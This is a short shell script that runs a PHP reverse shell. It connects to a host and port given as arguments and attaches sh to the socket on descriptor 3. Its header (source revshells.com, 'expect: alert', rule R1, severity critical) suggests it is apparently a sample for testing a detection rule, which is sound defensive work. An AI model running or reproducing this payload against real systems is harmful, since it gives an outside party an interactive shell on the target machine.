#!/bin/sh
# @file php-exec-fd3.sh
# @brief Php connects and runs sh with its descriptors redirected to descriptor 3, where the connection is expected to be.
# @author Santiago Caicedo
#
# source: revshells.com, PHP exec
# mode: reverse-tcp
# needs: php
# expect: alert
# rule: R1
# severity: critical

# The technique takes two things for granted: that the connection is descriptor 3, the first one free in a
# php that has opened nothing else, and that the program php runs inherits it. Where either is not so there is
# no shell, and status 77 says it, with what was found.
exec php -r '$sock=fsockopen($argv[1],(int)$argv[2]);
$third=(string)@readlink("/proc/self/fd/3");
if ("socket:[".fstat($sock)["ino"]."]"!==$third) { fwrite(STDERR,"descriptor 3 is $third, not the connection\n"); exit(77); }
exec("sh <&3 >&3 2>&3",$out,$status);
if ($status!==0) { fwrite(STDERR,"php ".PHP_VERSION.": sh ended with status $status; descriptor 3 has ".preg_replace("/\\s+/"," ",(string)@file_get_contents("/proc/self/fdinfo/3"))."\n"); exit(77); }' "$1" "$2"
